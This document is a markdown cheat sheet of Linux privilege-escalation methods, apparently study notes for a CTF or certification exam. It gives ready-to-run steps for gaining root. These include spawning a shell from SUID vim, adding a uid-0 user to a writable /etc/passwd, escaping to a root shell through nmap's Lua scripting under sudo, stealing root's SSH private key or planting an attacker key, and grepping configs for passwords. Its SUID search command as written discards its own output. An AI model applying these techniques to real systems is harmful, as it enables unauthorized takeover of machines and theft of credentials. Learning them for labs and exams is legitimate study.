# After getting the user-level access to the machine with 0.0.0.0 need to escalate the privileges to the root users.
### Method 1:
* Step 1: Check what ports open on IP like → `nmap -p- 0.0.0.0`
* Step 2: Access to the machine → `ssh ubuntu@0.0.0.0`
* Step 3: Enter the Password provide if any  → :`********** `
* Step 4: Run and check user  → :`whoami ` → `sudo -l` → `pwd `
* Step 5: If user in the sudo list which means can able to perform the root action → `pwd` ,`cd`, `cat` to open the root flag file. 

## Method 2 Additional Methods:
Search for passwords: Find any password can find in system `grep -i password /etc/*`

## Method 3: Exploiting SUID Binaries: 
* Run: `find / -perm -4000 -type f >/dev/null` → Look for files with   SUID (check for /find/ or /vim.basic).
* Check permissions: `ls -la /usr/bin/vim.basic`→ Look for `-rwsr-xr-x` (the s shows the file has SUID set, meaning it runs as root).
* Exploit: Run Vim with payload in terminal  : `vim -c ':!sh'`→ This gives a root shell because Vim runs with root privileges.
* Confirm: Run `whoami`→ You should see the root.

## Method 4: Checking File Permissions:
* Finding Files with Weak Permissions → `ls -la /etc/passwd /etc/shadow` → Look for files that have written permission for group and other users -rw-rw-r-- 1
* Escalation – Exploiting Weak Permissions on `/etc/passwd` `cp /etc/passwd /tmp/passwd`_backup→Edit `/etc/passwd `to add a new root user → `hacker:x:0:0:Hacker:/root:/bin/bash`
*  In terminal → `su hacker`
* Confirm: Run `whoami`→ You should see the root.

## Method 5: Root Gain access.
* After gaining the access to root machine in cmd run the→ `TF=$(mktemp)`
* And the run the → `echo 'os.execute("/bin/sh")'  >  $TF`
* And run →`sudo  nmap -- script=$TF`
This process is exploiting Nmap's scripting engine to run a custom Lua script that opens a root shell, allowing the attacker to gain root access by executing system commands as the root user.

## Method 6: Root Gain access(Horizontal)
* Simple after login to the remote server run - `sudo -l` which show do we have right to run the sudo if we don't have access it will display no pass but if it say other user got permission to bin/bash the follow below commands
* `sudo -u user2 /bin/bash` - will help to go on root with other user because that user got root access as seen in error message 

## Method 7: Root Gain access(Vertical)
* For example if can able to do ssh with normal user but can't access files inside the /root folder got to the .ssh folder copy the id_rsa key privite key.
* Copy the key in local or attacker machine as `nano id_rsa` 
* Give the file permission `chmod 600 id_rsa` 
* now try to access the remote system with `ssh root@0.0.0.0 -P 50706 -i id_rsa`.
**TIP: If you have access to change the authorized_key file in ssh can add public key of hacker to to autjorized_key file and login with hacker private key to server. 

## Method 8: Root Gain access
* Identify the password of the root using in the the var/www/html folder run - `cd var/www/html`
* Identify any file content the password by running - `ls`
* or run - `grep -nr "db-user"`
* Observer the output and get the password from any db config file.

## Method 8: Root Gain access
* Automate the process by : [Linenu](https://github.com/rebootuser/LinEnum )
* and : [Linpass](https://github.com/peass-ng/PEASS-ng/blob/master/linPEAS/README.md)
* From these tools able to find the CVE and later go to the exploit DB find and run those scripts to pass the exam